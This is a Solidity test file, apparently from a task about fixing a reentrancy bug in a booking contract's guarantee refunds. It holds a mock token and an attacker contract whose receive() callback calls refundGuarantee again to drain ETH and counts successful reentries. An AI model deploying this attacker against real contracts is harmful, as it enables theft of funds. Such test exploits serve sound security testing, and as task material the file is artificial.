// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {IPassToken} from "../IPassToken.sol";

interface IBooking {
    function addGuarantee() external payable;
    function buyPasses(uint256 amount) external;
    function reserveRoom(uint256 holdAmount) external;
    function checkOut(address member, uint256 holdAmount) external;
    function refundGuarantee() external;
    function withdrawGuarantee(uint256 amount) external;
    function setMemberRateBps(uint256 bps) external;
    function quoteMemberDiscount(uint256 fee) external view returns (uint256);
    function guarantees(address member) external view returns (uint256);
    function held(address member) external view returns (uint256);
    function passes(address member) external view returns (uint256);
    function memberRateBps() external view returns (uint256);
}

/// Test double, not a production ERC20: can deliberately return false without reverting.
contract BookingPassToken is IPassToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address user, uint256 amount) external {
        balanceOf[user] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external override returns (bool) {
        if (balanceOf[from] < amount || allowance[from][msg.sender] < amount) return false;
        balanceOf[from] -= amount;
        allowance[from][msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

/// Reuse this attacker for the task, original, and fixed implementations.
contract RefundReentrantMember {
    IBooking public immutable target;
    uint256 public attempts;
    uint256 public successfulReentries;

    constructor(IBooking booking) {
        target = booking;
    }

    function attack() external payable {
        require(msg.value == 1 ether, "Attack seed must be 1 ETH");
        target.addGuarantee{value: msg.value}();
        target.refundGuarantee();
    }

    receive() external payable {
        if (address(target).balance >= 1 ether) {
            attempts++;
            // Catch a rejected callback so the initial legitimate refund can succeed.
            (bool ok,) = address(target).call(abi.encodeCall(IBooking.refundGuarantee, ()));
            if (ok) successfulReentries++;
        }
    }
}
